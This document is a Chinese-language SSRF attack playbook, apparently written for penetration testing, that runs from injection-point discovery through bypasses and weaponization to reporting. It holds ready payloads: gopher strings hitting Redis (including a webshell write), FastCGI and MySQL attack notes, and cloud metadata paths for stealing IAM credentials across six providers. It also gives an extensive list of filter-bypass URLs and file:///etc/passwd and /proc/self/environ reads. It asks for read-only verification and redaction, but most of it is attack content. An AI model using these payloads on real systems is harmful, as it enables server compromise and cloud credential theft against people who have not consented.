# SSRF 深挖（发现→绕过→武器化→归因）

## 0. 注入点发现（不止 url 参数）
**参数名字典**：url src dest destination target host domain site page feed to from view show display check validate read fetch proxy proxyurl image img file fileurl download downloadUrl open openUrl redirect redirectUrl redirect_uri callback callbackUrl continue next return returnTo return_url goto out u action urlPath path document documentFolder folder backup init prev source consume access woocommerce OAuth oauth authorize token login auth sso sso_url media asset assets json xml data dataUri reference share shareUrl article blog topic feed show embed view render renderUrl html preview previewUrl display show gen generate convert parse import importUrl pull load loadUrl mount read readUrl store storeUrl clone fetch2 pull2 curl wget
**发现手法**：JS 正则提取（api 系）→ Arjun/param-miner 参数爆破 → 任何"输入 URL/文件 → 服务器代拉"的功能（预览/网页截图/转 PDF/图标下载/文件导入/webhook 测试/OAuth/SSO 回调/链接解析/头像拉取/office 导入）

## 1. 确认 SSRF（有回显）
```bash
# 自控 HTTP 监听 + 唯一 marker
curl "<注入点>=http://<操作机>:38080/<marker>"
# 监听日志命中 <marker> 且归因唯一 → SSRF 实锤
```

## 2. 盲 SSRF（无回显）
- OAST/DNSLog：interact.sh 自建、dnslog.cn、ceye.io、oast.fun
- 带唯一 marker 的子域：`<marker>.<dnslog>` → DNS 查询命中即实锤
- 响应时序差异（内网端口 open=快速 vs closed=慢）

## 3. 协议武器化（gopher 主攻）
```bash
# Redis 未授权（写计划任务/SSH key 前先只读验证）
gopher://127.0.0.1:6379/_%0D%0AINFO%0D%0AQUIT%0D%0A
# Redis 写 webshell（路径需已知）
gopher://127.0.0.1:6379/_%0D%0ASET%20x%20%22%3C%3Fphp%20...%3F%3E%22%0D%0ACONFIG%20SET%20dir%20...%0D%0A...
# FastCGI (PHP-FPM 9000) → 任意代码执行（构造器脚本生成 gopher payload）
# MySQL 无密码 → gopher 打 auth 包；有密码需构造响应包（复杂但可行）
# SMTP/HTTP 内部接口同理
```
注意：gopher 的 URL 编码必须完整（\r\n→%0D%0A），部分栈只支持一次跳转后使用。

## 4. 云 Metadata 凭据提取（SSRF 价值最高点）
| 云 | 端点 | 备注 |
|---|---|---|
| AWS | 169.254.169.254/latest/meta-data/iam/security-credentials/<role> | IMDSv2 需先 PUT /latest/api/token (header X-aws-ec2-metadata-token-ttl-seconds: 21600)——gopher 可构造 PUT |
| 阿里云 | 100.100.100.200/latest/meta-data/ + /ram/security-credentials/<role> | 角色名先 /latest/meta-data/ 列举 |
| 腾讯 | metadata.tencentyun.com/latest/meta-data/cam/security-credentials/<role> | |
| 华为 | 169.254.169.254/latest/meta-data/ | |
| GCP | metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | header: Metadata-Flavor: Google |
| Azure | 169.254.169.254/metadata/instance?api-version=2021-02-01 | header: Metadata: true |
- 拿到临时凭据 → 用对应 CLI/SDK 只读验证（sts get-caller-identity / GetCallerIdentity）→ 有效的 IAM 凭据 = critical
- 凭据只做只读列举证明影响（列桶/列角色），不增删资源

## 5. 绕过手法（按序全试）
```text
# IP 表示变换
http://2130706433/  http://0x7F000001/  http://017700000001/  http://127.1/
http://[::1]/  http://[::ffff:127.0.0.1]/  http://0.0.0.0/
# 域名技巧
自控域名 A 记录指向内网 IP；DNS Rebinding（rbndr.us 7F000001.7F000002 / 1u0x0r...rebinding.tech 首次解析公网二次解析内网）
公网 302 跳板：http://<公网跳板>/302?url=http://169.254.169.254/
封闭重定向链（页内 Location 二跳绕单次校验）
# 解析器差异
http://预期域名@169.254.169.254/        # userinfo 混淆
http://169.254.169.254%23@预期域名/     # %23=# 截断 fragment 混淆
//169.254.169.254   /\169.254.169.254   %2f%2f   http:\/169.254.169.254
URL 编码全量/双重：http:%2f%2f169.254.169.254
# 短链/通配 DNS：1.1.1.1.in-addr.arpa、make.a.dns.query.to.<wildcard-domain>、<rebind 域名服务>
```

## 6. 内网服务指纹（gopher/file 前先探测）
```text
端口 → 服务 → 武器化
6379 Redis → gopher INFO/写键
9000 PHP-FPM → FastCGI RCE payload
3306 MySQL → gopher 认证包
11211 Memcached → gopher stats
9200 ES → 内网数据
8500 Consul → 服务注册 RCE
2375 Docker API → 容器创建挂宿主 /
8080-8090 内部 Web → 逐个探测
169.254 各云 metadata → 凭据
```
- file:/// 协议可用时：file:///etc/passwd、file:///proc/self/environ、file:///c:/windows/win.ini（判系统）

## 7. 写回规约
- SSRF 实锤：OAST/DNS 命中日志截图（唯一 marker 归因）+ 注入请求原文
- 内网命中：端口/服务/回显片段
- 凭据类：脱敏（前6后4）+ 只读验证结果
- 每绕过一个防护层级记一条 fact（"过滤了 X → 用 Y 绕过"），为后续任务积累绕过知识
